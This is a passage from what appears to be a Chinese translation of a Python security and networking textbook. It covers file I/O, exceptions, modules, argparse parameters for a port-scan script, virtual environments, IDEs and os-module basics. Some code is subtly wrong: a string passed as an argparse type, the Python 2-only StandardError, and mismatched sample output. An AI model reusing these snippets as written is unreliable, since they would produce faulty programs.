可以使用 `write()` 方法写入文本文件，它只需要一个参数，该参数表示将被传输到已打开文件的字符串。你可以在 `write_lines.py` 文件中找到以下代码：

```python
try:
    myfile = open('newfile.txt', 'wt')
    for i in range(10):
        myfile.write("line #" + str(i+1) + "\n")
    myfile.close()
except IOError as error:
    print("I/O error occurred: ", str(error.errno))
```

在前面的代码中，我们可以看到如何创建一个名为 `newfile.txt` 的新文件。打开模式 `wt` 表示文件以写入模式和文本格式创建。

在 Python 中有多种打开和创建文件的方法，但最安全的方法是使用 `with` 关键字，在这种情况下，我们使用的是 **上下文管理器** 方法。当我们使用 `open` 语句时，Python 将关闭文件的责任委托给开发者，这种做法可能会引发错误，因为开发者有时会忘记关闭它。

开发者可以使用 `with` 语句以安全的方式处理这种情况。`with` 语句会自动关闭文件，即使引发了异常。使用这种方法，我们有一个优势，即文件会自动关闭，我们不需要调用 `close()` 方法。

你可以在 `creating_file.py` 文件中找到以下代码：

```python
def main():
    with open('test.txt', 'w') as file:
        file.write("this is a test file")
```

if __name__ == '__main__':
    main()

前面的代码使用上下文管理器打开一个文件，并将文件作为对象返回。然后我们调用 `file.write("this is a test file")`，将其写入创建的文件中。在这种情况下，`with` 语句会为我们处理文件的关闭，因此我们无需考虑这一点。

> **重要提示**

关于 `with` 语句的更多信息，你可以查阅官方文档：https://docs.python.org/3/reference/compound_stmts.html#the-with-statement。

至此，我们已经回顾了 Python 中处理文件的部分。使用这些方法的主要优势在于，它们提供了一种简便的方式，可以自动化操作系统中的文件管理流程。

在下一节中，我们将回顾如何在 Python 脚本中管理异常。我们将回顾 Python 中可以包含在脚本中的主要异常类型。

## 学习并理解 Python 中的异常管理

每次你的代码以非预期方式执行时，Python 会停止你的程序，并创建一种特殊的数据类型，称为**异常**。异常或运行时错误发生在程序执行期间。异常是 Python 在程序执行过程中检测到的错误。如果解释器遇到异常情况，例如尝试将数字除以 0 或尝试访问不存在的文件，就会创建或抛出一个异常，告知用户存在问题。

当异常未被正确处理时，执行流会被中断，控制台会显示与异常相关的信息，以便读者可以根据异常返回的信息解决问题。异常可以被处理，以避免程序终止。

让我们看一些异常的例子：

```
>>> 4/0
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
ZeroDivisionError: division by zero
```

```
>>> a+4
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
NameError: name 'a' is not defined
>>> "4"+4
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
TypeError: Can't convert 'int' object to str implicit
```

在前面的例子中，我们可以看到异常回溯，它由导致异常的调用列表组成。正如我们在堆栈跟踪中看到的，错误是由执行 Python 中不允许的操作引起的。

> **重要提示**

Python 提供了有效的方法，允许你观察异常、识别异常并高效处理异常。这是可能的，因为所有潜在的异常都有其明确的名称，因此你可以对它们进行分类并做出适当反应。我们将在 *Python 脚本开发环境* 部分回顾一些工具，以及一些有趣的技术，例如调试。

在 Python 中，我们可以使用 `try/except` 块来解决与异常处理相关的情况。现在，程序尝试执行除以零的操作。当错误发生时，异常管理器捕获错误并打印与异常相关的信息：

```
>>> try:
...     print("10/0=",str(10/0))
... except Exception as exception:
...     print("Error =",str(exception))
...
Error = division by zero
```

`try` 关键字开始一个代码块，该代码块可能执行正确，也可能不正确。接下来，Python 尝试执行一些操作；如果失败，则会引发异常，Python 开始寻找解决方案。

此时，`except` 关键字开始一段代码，如果 `try` 块中的任何内容出错，该代码将被执行——如果在前面的 `try` 块中引发了异常，它将在这里失败，因此位于 `except` 关键字之后的代码应该对引发的异常做出适当反应。以下代码引发了一个与访问列表中不存在的元素相关的异常：

```
>>> try:
...     list=[]
...     element=list[0]
... except Exception as exception:
...     print("Exception=",str(exception))
...
Exception= list index out of range
```

在前面的代码中，当尝试访问空列表的第一个元素时会产生异常。

在下面的例子中，我们将所有这些功能与处理文件时的异常管理结合起来。如果在文件系统中找不到文件，会抛出 `IOError` 类型的异常，我们可以通过 `try . .except` 块来捕获它。你可以在 `read_file_exception.py` 文件中找到以下代码：

```
try:
    file_handle = open("myfile.txt", "r")
except IOError as exception:
    print("Exception IOError: Unable to read from myfile ", exception)
except Exception as exception:
    print("Exception: ", exception)
else:
    print("File read successfully")
    file_handle.close()
```

在前面的代码中，我们处理了以读取模式打开文件时的异常，如果文件不存在，它将抛出消息 "Exception IOError: Unable to read from myfile [Errno 2] No such file or directory: 'myfile.txt'"。

Python 3 定义了 63 个内置异常，所有这些异常都形成了一个树状层次结构。一些内置异常更通用（它们包含其他异常），而另一些则完全具体。我们可以说，异常越接近根节点，它就越通用（抽象）。

这里列出了一些默认可用的异常（它们派生的类在括号中）：

- BaseException：所有异常继承的类。
- Exception (BaseException)：异常是名为 BaseException 的更通用类的特例。
- ZeroDivisionError (ArithmeticError)：当除法的第二个参数为 0 时引发的异常。这是名为 ArithmeticError 的更通用异常类的特例。
- EnvironmentError (StandardError)：这是与输入/输出相关的错误的父类。
- IOError (EnvironmentError)：这是输入/输出操作中的错误。
- OSError (EnvironmentError)：这是系统调用中的错误。
- ImportError (StandardError)：未找到你想要导入的模块或模块元素。

所有内置的 Python 异常形成了一个类层次结构。以下脚本以树状打印形式转储所有预定义的异常类。

你可以在 `get_exceptions_tree.py` 文件中找到以下代码：

```
def printExceptionsTree(ExceptionClass, level = 0):
    if level > 1:
        print("    |" * (level - 1), end="")
    if level > 0:
        print("    +---", end="")
    print(ExceptionClass.__name__)
    for subclass in ExceptionClass.__subclasses__():
        printExceptionsTree(subclass, level+1)
printExceptionsTree(BaseException)
```

由于树是递归数据结构的完美示例，递归似乎是遍历它的最佳工具。`printExceptionsTree()` 函数接受两个参数：

- 树中的一个点，我们从该点开始遍历树
- 一个级别，用于构建树分支的简化图

这可能是前面脚本的部分输出：

```
BaseException
    +---Exception
    |    +---TypeError
    |    +---StopAsyncIteration
    |    +---StopIteration
    |    +---ImportError
    |    |    +---ModuleNotFoundError
    |    |    +---ZipImportError
    |    +---OSError
    |    |    +---ConnectionError
    |    |    |    +---BrokenPipeError
    |    |    |    +---ConnectionAbortedError
    |    |    |    +---ConnectionRefusedError
    |    |    |    +---ConnectionResetError
    |    |    +---BlockingIOError
    |    |    +---ChildProcessError
    |    |    +---FileExistsError
    |    |    +---FileNotFoundError
    |    |    +---IsADirectoryError
    |    |    +---NotADirectoryError
    |    |    +---InterruptedError
    |    |    +---PermissionError
    |    |    +---ProcessLookupError
    |    |    +---TimeoutError
    |    |    +---UnsupportedOperation
    |    |    +---herror
    |    |    +---gaierror
    |    |    +---timeout
    |    |    +---Error
    |    |    |    +---SameFileError
    |    |    +---SpecialFileError
    |    |    +---ExecError
    |    |    +---ReadError
```

在上一个脚本的输出中，我们可以看到Python异常类的根是BaseException类（这是所有其他异常的超类）。对于遇到的每个类，它执行以下操作集：

-   打印其名称，该名称取自`__name__`属性。
-   遍历由`__subclasses__()`方法提供的子类列表，并递归调用`printExceptionsTree()`函数，相应地增加嵌套级别。

现在你已经了解了用于处理Python的函数、类、对象和异常，让我们继续学习如何管理模块和包。同时，我们将回顾一些用于管理参数的模块的使用，包括argparse和optparse。

## Python模块和包

在本节中，你将学习Python如何提供以可扩展方式构建的模块，并为开发者提供创建自己模块的可能性。

## Python中的模块是什么？

**模块**是一个函数、类和变量的集合，我们可以用它来实现应用程序。标准Python发行版附带了大量可用的模块。模块具有双重目的，其中我们可以强调：

-   将具有多行代码的程序分解为更小的部分。
-   提取一组在程序中经常使用的定义以供重用。这可以防止，例如，不得不将函数从一个程序复制到另一个程序。

模块可以指定为包含Python定义和声明的文件。文件必须具有.py扩展名，其名称对应于模块的名称。我们可以从在.py文件中定义一个简单的模块开始。我们将在`my_functions.py`文件中定义一个简单的`message(name)`函数，该函数将打印"Hi, {name}. This is my first module"。

你可以在`first_module`文件夹内的`my_functions.py`文件中找到以下代码：

```
def message(name):
    print(f"Hi {name}. This is my first module")
```

在我们的`main.py`文件中，我们可以将此文件作为模块导入并使用`message(name)`方法。你可以在`main.py`文件中找到以下代码：

```
import my_functions
def main():
    my_functions.message("Python")
if __name__ == '__main__':
    main()
```

当导入模块时，其内容由Python隐式执行。你已经知道模块可以包含指令和定义。通常，语句用于初始化模块，并且仅在模块名称首次出现在import语句中时执行。

这就是我们在Python脚本中定义一个非常简单的Python模块所需要的一切。

## 如何在Python中导入模块

要在解释器或另一个模块中使用模块的定义，必须首先导入它。为此，使用import关键字。一旦模块被导入，其定义可以通过点.运算符访问。

我们可以如下导入模块的一个或多个名称。这允许我们直接访问模块中定义的名称，而不必使用点.运算符。

```
>>> from my_functions import message
>>> message('python')
```

我们也可以使用*运算符导入模块的所有函数。

```
>>> from my_functions import *
>>> message('python')
```

访问导入模块的任何元素都是通过命名空间完成的，后跟一个点（.）和要获取的元素的名称。在Python中，命名空间是import关键字之后指定的名称，即模块的路径（命名空间）。

也可以通过别名来缩写命名空间。为此，在导入期间，分配关键字as，后跟别名，我们将来将使用该别名引用该导入的命名空间。这样，我们可以使用as保留字重新定义将在模块内使用的名称：

```
>>> from my_functions import message as my_message
>>> my_message('python')
Hi python. This is my first module
```

## 从模块获取信息

我们可以使用dir()方法从特定模块获取有关方法和其他实体的更多信息。此方法返回一个列表，其中包含模块中包含的所有定义（变量、函数、类等）。例如，如果我们使用之前创建的my_functions模块执行此方法，我们将得到以下结果：

```
>>> dir(my_functions)
['__builtins__', '__cached__', '__doc__', '__file__', '__loader__', '__name__', '__package__', '__spec__', 'message']
```

dir()方法返回一个按字母顺序排序的列表，其中包含作为参数传递给函数的任何名称所标识的模块中所有可用实体的名称。例如，你可以运行以下代码来打印sys模块中所有实体的名称。我们可以使用以下指令获取内置模块的列表：

```
>>> import sys
>>> sys.builtin_module_names
('_abc', '_ast', '_codecs', '_collections', '_functools', '_imp', '_io', '_locale', '_operator', '_signal', '_sre', '_stat', '_string', '_symtable', '_thread', '_tracemalloc', '_warnings', '_weakref', 'atexit', 'builtins', 'errno', 'faulthandler', 'gc', 'itertools', 'marshal', 'posix', 'pwd', 'sys', 'time', 'xxsubtype')
>>> dir(sys)
['__breakpointhook__', '__displayhook__', '__doc__', '__excepthook__', '__interactivehook__', '__loader__', '__name__', '__package__', '__spec__', '__stderr__', '__stdin__', '__stdout__', '__unraisablehook__', '_base_executable', '_clear_type_cache', '_current_frames', ...]
```

我们可以导入的其他模块保存在文件中，这些文件位于解释器中指示的路径中：

```
>>> sys.path
['', '/usr/lib/python3.4', '/usr/lib/python3.4/plat-x86_64-linux-gnu', '/usr/lib/python3.4/lib-dynload', '/usr/local/lib/python3.4/dist-packages', '/usr/lib/python3/dist-packages']
```

在前面的代码中，我们使用dir()方法从sys模块获取所有名称实体。

## Python模块和Python包之间的区别

就像我们将函数和其他定义分组到模块中一样，Python包允许你以层次结构的方式组织和构建构成程序的不同模块。此外，包使得多个同名模块可以存在而不会导致错误。

包只是一个包含其他包和模块的目录。此外，在Python中，要使目录被视为包，它必须包含一个名为`__init__.py`的模块。在大多数情况下，此文件将为空；但是，它可以用于初始化与包相关的代码。在模块和包之间的主要区别中，我们可以强调以下几点：

-   **模块：** 我们创建的每个.py文件都称为模块。在模块中创建的元素（函数、类等）可以被导入以在另一个模块中使用。我们将用于导入模块的名称是文件的名称。
-   **包：** 包是一个包含.py文件的文件夹，并包含一个名为`__init__.py`的文件。此文件不需要包含任何指令。包同时也可以包含其他子包。

## 在Python中管理参数

在Python中，通常在命令行上使用的脚本使用参数，以便在用户运行某个命令时为他们提供选项。要完成此任务，其中一个选项是使用argparse模块，该模块在安装Python时默认安装。

一个有趣的选择是可以使用type属性指示参数的类型。例如，如果我们想将某个参数视为整数，那么我们可以这样做：

```
parser.add_argument("-param", dest="param", type="int")
```

另一件可以帮助我们拥有更具可读性代码的事情是声明一个充当参数全局对象的类。例如，如果我们想同时将多个参数传递给一个函数，我们可以使用上述全局对象，该对象包含全局执行参数。

你可以在params_global_argparse.py文件中找到以下代码：

```
import argparse
class Parameters:
    """Global parameters"""
```

def __init__(self, **kwargs):
    self.param1 = kwargs.get("param1")
    self.param2 = kwargs.get("param2")

def view_parameters(input_parameters):
    print(input_parameters.param1)
    print(input_parameters.param2)

parser = argparse.ArgumentParser(description='Testing parameters')
parser.add_argument("-p1", dest="param1", help="parameter1")
parser.add_argument("-p2", dest="param2", help="parameter2")
params = parser.parse_args()
input_parameters = Parameters(param1=params.param1, param2=params.param2)
view_parameters(input_parameters)

在前面的脚本中，我们使用了 `argparse` 模块来获取参数，并将这些参数封装到一个 `Parameters` 类的对象中。

更多信息，你可以查看官方网站：https://docs.python.org/3/library/argparse.html。

在下面的示例中，我们使用 `argparse` 模块来管理那些可用于执行端口扫描的参数，例如 IP 地址、端口和详细级别。你可以在 `params_port_scanning.py` 文件中找到以下代码：

```python
import argparse
if __name__ == "__main__":
    description = """ Uses cases:
        + Basic scan:
            -target 127.0.0.1
        + Specific port:
            -target 127.0.0.1 -port 21
        + Port list:
            -target 127.0.0.1 -port 21,22
        + Only show open ports
            -target 127.0.0.1 --open True """
    parser = argparse.ArgumentParser(description='Port scanning',
    epilog=description,
    formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("-target", metavar='TARGET', dest="target",
        help="target to scan", required=True)
    parser.add_argument("-ports", dest="ports",
        help="Please, specify the target port(s) separated by comma[80,8080 by default]",
        default="80,8080")
    parser.add_argument('-v', dest='verbosity', default=0, action="count",
        help="verbosity level: -v, -vv, -vvv.")
    parser.add_argument("--open", dest="only_open", action="store_true",
        help="only display open ports", default=False)
```

使用 `add_argument()` 方法设置必要的参数后，我们就可以使用解析器模块的 `parse_args()` 方法来访问这些参数的值。之后，我们可以使用 `params` 变量来访问这些参数。

```python
params = parser.parse_args()
print("Target:" + params.target)
print("Verbosity:" + str(params.verbosity))
print("Only open:" + str(params.only_open))
portlist = params.ports.split(',')
for port in portlist:
    print("Port:" + port)
```

使用 `-h` 选项运行上述脚本，会显示它接受的参数和一些执行用例。

```
$ python params_port_scanning.py -h
usage: params_port_scanning.py [-h] -target TARGET [-ports PORTS]
[-v] [--open]
Port scanning
optional arguments:
  -h, --help            show this help message and exit
  -target TARGET        target to scan
  -ports PORTS          Please, specify the target port(s) separated by comma[80,8080 by default]
  -v                    verbosity level: -v, -vv, -vvv.
  --open                only display open ports
Uses cases:
+ Basic scan:
    -target 127.0.0.1
+ Specific port:
    -target 127.0.0.1 -port 21
+ Port list:
    -target 127.0.0.1 -port 21,22
+ Only show open ports
    -target 127.0.0.1 --open True
```

在不带任何参数运行上述脚本时，我们会收到一条错误消息，指出 `target` 参数是必需的。

```
$ python params_port_scanning.py
usage: params_port_scanning.py [-h] -target TARGET [-ports PORTS] [-v] [--open]
params_port_scanning.py: error: the following arguments are required:
-target
```

在带 `target` 参数运行上述脚本时，我们会得到其他参数的默认值。例如，`verbosity` 的默认值是 0，`ports` 的默认值是 80 和 8080。

```
$ python params_port_scanning.py -target localhost
Params:Namespace(only_open=False, ports='80,8080', target='localhost', verbosity=0)
Target:localhost
Verbosity:0
Only open:False
Port:80
Port:8080
```

在带 `target`、`ports` 和 `verbosity` 参数运行上述脚本时，我们会得到这些参数的新值。

```
$ python params_port_scanning.py -target localhost -ports 22,23 -vv
Params:Namespace(only_open=False, ports='22,23', target='localhost', verbosity=2)
Target:localhost
Verbosity:2
Only open:False
Port:22
Port:23
```

## 使用 OptionParser 管理参数

Python 提供了一个名为 `OptionParser` 的类来管理命令行参数。`OptionParser` 是 `optparse` 模块的一部分，该模块由标准库提供。`OptionParser` 允许你对命令行参数执行一系列非常有用的操作：

-   如果未提供某个参数，则指定一个默认值。
-   它支持参数标志（存在或不存在）和带值的参数。
-   它支持传递参数的不同格式。

让我们使用 `OptionParser` 来管理参数，就像我们之前使用 `argparse` 模块看到的那样。在此处提供的代码中，命令行参数用于传入变量。

你可以在 `params_global_optparser.py` 文件中找到以下代码：

```python
from optparse import OptionParser
class Parameters:
    """Global parameters"""
    def __init__(self, **kwargs):
        self.param1 = kwargs.get("param1")
        self.param2 = kwargs.get("param2")

def view_parameters(input_parameters):
    print(input_parameters.param1)
    print(input_parameters.param2)

parser = OptionParser()
parser.add_option("--p1", dest="param1", help="parameter1")
parser.add_option("--p2", dest="param2", help="parameter2")
(options, args) = parser.parse_args()
input_parameters = Parameters(param1=options.param1, param2=options.param2)
view_parameters(input_parameters)
```

前面的脚本演示了 `OptionParser` 类的使用。它为命令行参数提供了一个简单的接口，允许你为每个命令行选项定义某些属性。它还允许你指定默认值。如果未提供某些参数，它允许你抛出特定的错误。

更多信息，你可以查看官方网站：https://docs.python.org/3/library/optparse.html。

现在你知道了 Python 如何管理模块和包，让我们继续学习如何使用 `virtualenv` 工具管理依赖项和创建虚拟环境。

## 管理依赖项和虚拟环境

在本节中，你将能够了解如何使用 `pip` 和 `virtualenv` 管理依赖项和执行环境。

## 在 Python 项目中管理依赖项

如果我们的项目依赖于其他库，目标将是拥有一个包含这些依赖项的文件，以便我们的模块能够尽可能快地构建和分发。为此，我们可以创建一个名为 `requirements.txt` 的文件，其中包含模块所需的所有依赖项。

要安装所有依赖项，我们可以使用 `pip` 工具执行以下命令：

```
$ pip install -r requirements.txt
```

这里，`pip` 是 Python 包和依赖项管理器，`requirements.txt` 是保存项目所有依赖项的文件。

> 提示
在 Python 生态系统中，我们可以找到管理 Python 项目依赖项和包的新项目。例如，poetry (https://python-poetry.org) 是一个处理依赖项安装以及构建和打包 Python 包的工具。

## 安装 Python 模块

Python 拥有一个活跃的开发者和用户社区，他们开发标准 Python 模块以及第三方开发的模块和包。**Python Package Index**，或 PyPI (https://pypi.org)，是 Python 编程语言中第三方应用程序的官方软件包仓库。

要安装新的 Python 包，你有以下选择：

-   使用根据你使用的操作系统和发行版打包的包。例如，使用 `apt-cache show <package>`
-   在你的计算机上安装 `pip`，并以超级用户身份安装我们感兴趣的 Python 包。这个解决方案可能会给我们带来很多问题，因为我们可能会破坏系统上安装的 Python 包版本之间的依赖关系，并且某些包可能会停止工作。
-   使用虚拟环境：它是一种机制，允许你管理 Python 程序和包，而无需管理权限，也就是说，任何没有特权的用户都可以拥有一个或多个“隔离空间”，在其中可以安装不同版本的 Python 程序和包。要创建虚拟环境，我们可以使用 `virtualenv` 程序或 `venv` 模块。

## 生成 requirements.txt 文件

我们还可以从项目源代码创建 `requirements.txt` 文件。为此，我们可以使用 `pipreqs` 模块，其代码可以从 GitHub 仓库 https://github.com/bndr/pipreqs 下载。

这样，该模块可以通过 `pip install pipreqs` 命令安装，也可以通过 GitHub 代码仓库使用 `python setup.py install` 命令安装。

有关该模块的更多信息，你可以参考官方 PyPI 页面 https://pypi.org/project/pipreqs/。

要生成 `requirements.txt` 文件，你可以执行以下命令：

```
$ pipreqs <path_project>
```

## 使用虚拟环境

使用 Python 时，强烈建议你使用虚拟环境。**虚拟环境**为安装 Python 模块提供了一个单独的环境，以及 Python 可执行文件和相关文件的隔离副本。

你可以根据需要拥有任意数量的虚拟环境，这意味着你可以配置多个模块配置，并且可以轻松地在它们之间切换。

## 配置 virtualenv

当你在本地计算机上安装 Python 模块而无需使用虚拟环境时，你是在操作系统全局范围内安装它。通常，这种安装需要用户 root 管理员权限，并且 Python 模块是为每个用户和项目单独配置的。

此时的最佳方法是，如果你需要处理多个 Python 项目，或者你正在处理几个共享某些模块的项目，那么就创建一个 Python 虚拟环境。

virtualenv 是一个 Python 模块，它使你能够构建隔离的虚拟环境。本质上，你必须创建一个包含项目所需的所有可执行文件和模块的文件夹。你可以按照以下方式安装 virtualenv：

1.  输入以下命令：
    ```bash
    $ sudo pip install virtualenv
    ```

2.  要创建一个新的虚拟环境，请创建一个新文件夹，并从命令行进入该文件夹：
    ```bash
    $ cd your_new_folder
    $ virtualenv name-of-virtual-environment
    $ source bin/activate
    ```

3.  一旦激活，你将拥有一个干净的模块和库环境，并且你必须下载项目的依赖项，以便使用以下命令将它们复制到此目录中：
    ```bash
    (venv) > pip install -r requirements.txt
    ```

执行此命令将在你当前的工作目录中启动一个以指定名称命名的文件夹，其中包含所有 Python 可执行文件和 pip 模块，该模块允许你在虚拟环境中安装不同的包。

> **重要提示**

如果你使用的是 Python 3.3+，virtualenv 已包含在标准库中。你可以在 Python 文档中获取 virtualenv 的安装更新：https://docs.python.org/3/library/venv.html。

4.  virtualenv 就像一个沙箱，当你工作时，项目的所有依赖项都将安装在其中，并且所有模块和依赖项都保持分离。如果用户在他们的机器上安装了相同版本的 Python，相同的代码将在虚拟环境中工作，无需任何更改。

既然你知道了如何安装自己的虚拟环境，让我们继续回顾用于 Python 脚本的开发环境，包括 Python IDLE 和 PyCharm。

## 用于 Python 脚本的开发环境

在本节中，我们将回顾 PyCharm 和 Python IDLE 作为 Python 脚本的开发环境。

## 设置开发环境

为了快速开发和调试 Python 应用程序，有必要使用**集成开发环境 (IDE)**。如果你想尝试不同的选项，我们建议你查看 Python 官方网站上的列表，你可以在那里根据你的操作系统和需求查看工具：

https://wiki.python.org/moin/IntegratedDevelopmentEnvironments

在所有环境中，我们将关注以下两个：

- **Python IDLE**: https://docs.python.org/3/library/idle.html
- **PyCharm**: http://www.jetbrains.com/pycharm

## 使用 Python IDLE 调试

Python IDLE 是在操作系统中安装 Python 时安装的默认 IDE。Python IDLE 允许你调试脚本并在 Python shell 控制台中查看错误和异常：

![](img/94718076aff7986b25e38f5571b77c9e_65_0.png)

在前面的截图中，我们可以看到 Python shell 中的输出，异常与**文件未找到**有关。

## PyCharm

PyCharm (https://www.jetbrains.com/pycharm) 是一个多平台工具，我们可以在许多操作系统上找到它，例如 Windows、Linux 和 macOS X。PyCharm 有两个版本，社区版和技术版，在功能上存在差异，涉及 Web 框架集成和数据库支持。这个开发环境的主要优点如下：

- 自动完成、语法高亮、分析工具和重构
- 与 Web 框架集成，例如 Django 和 Flask
- 高级调试器
- 与版本控制系统连接，例如 Git、CVS 和 SVN

在下面的截图中，我们可以看到如何在 PyCharm 中配置 virtualenv：

![](img/94718076aff7986b25e38f5571b77c9e_66_0.png)

图 1.2：在 PyCharm 中配置 virtualenv

在前面的截图中，我们正在设置与使用 **Virtualenv** 为项目建立新环境相关的配置。

## 使用 PyCharm 调试

在这个例子中，我们正在调试一个应用了简单继承的 Python 脚本。一个有趣的话题是可以在我们的脚本中添加断点的可能性。在下面的截图中，我们正在类 ChildClass 的 `__init__` 方法中设置一个断点：

![](img/94718076aff7986b25e38f5571b77c9e_67_0.png)

图 1.3：在 PyCharm 中设置断点

通过 **View Breakpoint** 选项，我们可以看到在脚本中建立的断点：

![](img/94718076aff7986b25e38f5571b77c9e_68_0.png)

*图 1.4：在 PyCharm 中查看断点*

在下面的截图中，我们可以可视化包含我们正在调试的值的参数值：

![](img/94718076aff7986b25e38f5571b77c9e_68_1.png)

*图 1.5：在 PyCharm 中调试变量*

通过这种方式，我们可以知道运行时每个变量的状态，以及修改它们的值以改变脚本的逻辑。

## 总结

在本章中，我们学习了如何在 Windows 和 Linux 操作系统上安装 Python。我们回顾了主要的数据结构和集合，例如列表、元组和字典。我们还回顾了函数、管理异常以及如何创建类和对象，以及属性和特殊方法的使用。然后我们探讨了开发环境和引入 Python 编程的方法论。最后，我们回顾了用于 Python 脚本开发的主要开发环境 PyCharm 和 Python IDLE。

在下一章中，我们将探索用于处理操作系统和文件系统、线程和并发的编程系统包。

## 问题

在结束之际，这里有一系列问题供你测试关于本章材料的知识。你可以在*附录*的*评估*部分找到答案：

1.  Python 中的哪种数据结构允许我们将值与键关联起来？
2.  我们可以使用哪些方法向列表中添加元素？
3.  在 Python 中，我们可以遵循什么方法来以简单安全的方式处理文件和管理异常？
4.  与输入/输出相关的错误的 Python 父类是什么？
5.  哪些 Python 模块使你能够构建虚拟环境？

## 延伸阅读

在这些链接中，你可以找到更多关于上述工具的信息以及我们分析的一些模块的 Python 官方文档：

- **Python 3.10 版本库**: https://docs.python.org/3.10/library
- **Virtualenv 文档**: https://virtualenv.pypa.io/en/latest/
- **Python 集成开发环境**: https://wiki.python.org/moin/IntegratedDevelopmentEnvironments

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_70_0.png)

# 2 系统编程包

在本章中，我们继续学习与**操作系统 (OS)** 和文件系统交互的不同方式。你将从本章中获得的关于不同编程包的知识，将被证明对于自动化某些可以提高脚本效率的任务非常有用。

在本章中，我们将探讨 Python 中可用于处理操作系统和文件系统的主要模块。此外，我们将回顾如何使用 subprocess 模块执行命令。最后，我们将回顾线程管理以及用于多线程和并发的其他模块。本章将涵盖以下主题：

- 在 Python 中与操作系统交互
- 在 Python 中处理文件系统
- 使用 subprocess 模块执行命令
- 在 Python 中处理线程
- Python 中的多线程和并发

## 技术要求

你需要一些关于操作系统中命令执行的基础知识，才能充分利用本章内容。此外，在开始之前，请在本地机器上安装 Python 发行版。我们将使用 Python 3.10 版本，可从 https://www.python.org/downloads 获取。

本章中的一些示例需要安装以下程序：

```
Nmap 端口扫描器: https://nmap.org/
```

## 在Python中与操作系统交互

OS模块是访问操作系统中各种功能的最佳机制之一。你对该模块的使用将取决于所使用的操作系统。例如，根据你是在Windows还是Linux操作系统上执行，需要使用不同的命令，因为文件系统不同。

该模块使我们能够与操作环境、文件系统和权限进行交互。你可以在os_module子文件夹中的check_filename.py文件中找到以下代码：

```python
import sys
import os
if len(sys.argv) == 2:
    filename = sys.argv[1]
    if not os.path.isfile(filename):
        print('[-] ' + filename + ' does not exist.')
        exit(0)
    if not os.access(filename, os.R_OK):
        print('[-] ' + filename + ' access denied.')
        exit(0)
```

在前面的代码中，我们检查作为命令行参数传递的文本文件名是否作为文件存在，以及当前用户是否对该文件具有读取权限。

执行前面的脚本需要传递一个文件名参数来检查它是否存在。为此，我们使用检查是否传递了两个参数的指令。以下是一个针对不存在文件的执行示例：

```
$ python check_filename.py file_not_exits.py
file_not_exits.py
[+] file_not_exits.py does not exist.
```

除此之外，我们还可以使用os模块通过os.getcwd()方法列出当前工作目录的内容。你可以在os_module子文件夹中的show_content_directory.py文件中找到以下代码：

```python
import os
pwd = os.getcwd()
list_directory = os.listdir(pwd)
for directory in list_directory:
    print('[+] ',directory)
```

前面代码的主要步骤如下：

- 调用os.getcwd()方法检索当前工作目录路径，并将该值存储在pwd变量中。
- 调用os.listdir()方法获取当前工作目录中的文件名和目录。
- 遍历目录列表以获取文件和目录。

以下是从os模块检索信息的主要方法：

- os.system()允许我们执行shell命令。
- os.listdir(path)返回一个包含作为参数传递的目录内容的列表。
- os.walk(path)遍历提供的路径目录中的所有目录，并返回三个值：路径目录、子目录的名称以及当前目录路径中的文件名列表。

让我们理解os.listdir(path)和os.walk(path)方法的工作原理。在下面的示例中，我们检查当前路径内的文件和目录。你可以在os_module子文件夹中的check_files_directory.py文件中找到以下代码：

```python
import os
for root, directories, files in os.walk(".",topdown=False):
    # Iterate over the files in the current "root"
    for file_entry in files:
        # create the relative path to the file
        print('[+] ',os.path.join(root,file_entry))
        for name in directories:
            print('[++] ',name)
```

Python附带了两个不同的函数，可以返回文件列表。第一个选项是使用os.listdir()方法。此方法提供了将特定路径作为参数传递的可能性。如果不传递文件路径参数，你将获得当前目录中文件的名称。

另一个替代方案是使用os.walk()方法，它充当生成器函数。也就是说，当执行时，它返回一个生成器对象，该对象实现了迭代协议。

在每次迭代中，此方法返回一个包含三个元素的元组：

- 作为目录名称的当前路径
- 子目录名称列表
- 非目录文件名列表

因此，通常调用os.walk时，会将这三个元素中的每一个都分配给for循环中的单独变量：

```python
>>> import os
>>> for currentdir, dirnames, filenames in os.walk('.'):
...     print(filenames)
```

前面的for循环将在处理当前目录中的子目录时继续。例如，前面的代码将打印当前目录下的所有子目录。

在下面的示例中，我们使用os.walk()方法计算当前目录下的文件数量。你可以在os_module子文件夹中的count_files_directory.py文件中找到以下代码：

```python
import os
file_count = 0
for currentdir, dirnames, filenames in os.walk('.'):
    file_count += len(filenames)
print("The number of files in current directory are:", file_count)
```

在前面的代码中，我们初始化file_count变量，并在当前目录中找到文件名时递增。

在下面的示例中，我们正在计算每种类型的文件有多少。对于此任务，我们可以使用os.path.splitext(filename)方法，该方法返回文件名和扩展名本身。你可以使用collections模块中的Counter类来计算项目。

你可以在os_module子文件夹中的count_files_extension_directory.py文件中找到以下代码：

```python
import os
from collections import Counter
counts = Counter()
for currentdir, dirnames, filenames in os.walk('.'):
    for filename in filenames:
        first_part, extension = os.path.splitext(filename)
        counts[extension] += 1
for extension, count in counts.items():
    print(f"{extension:8}{count}")
```

前面的代码遍历当前目录下的每个目录，并获取每个文件名的扩展名。我们使用此扩展名在counts字典中存储每个扩展名的文件数量。最后，你可以使用items()方法打印该字典中的键和值。

此外，我们可以使用os接口来访问系统信息并获取操作系统中的环境变量。你可以在os_module子文件夹中的get_os_environment_variables.py文件中找到以下代码：

```python
#!/usr/bin/python3
import os
print(os.getcwd())
print(os.getuid())
print(os.getenv("PATH"))
print(os.environ)
for environ in os.environ:
    print(environ)
for key, value in os.environ.items():
    print(key,value)
```

执行前面的脚本时，你可以看到操作系统中定义的一些环境变量，例如与Python安装相关的变量：

```
$ python get_os_environment_variables.py
CONDA_EXE /home/linux/anaconda3/bin/conda
CONDA_PYTHON_EXE /home/linux/anaconda3/bin/python
CONDA_SHLVL 1
CONDA_PREFIX /home/linux/anaconda3
CONDA_DEFAULT_ENV base
CONDA_PROMPT_MODIFIER (base)
```

## 在Python中处理文件系统

处理文件时，能够遍历文件系统并使用os模块确定文件类型非常重要。

此外，你可能希望遍历文件系统或确定文件的位置以操作它们。在本节中，我们将解释如何处理文件系统、访问文件和目录，以及如何处理ZIP文件。

## 处理文件和目录

正如我们在上一节中看到的，通过递归遍历主目录来查找新文件夹可能很有趣。在这个例子中，我们看到如何在目录内递归搜索并获取该目录内所有文件的名称：

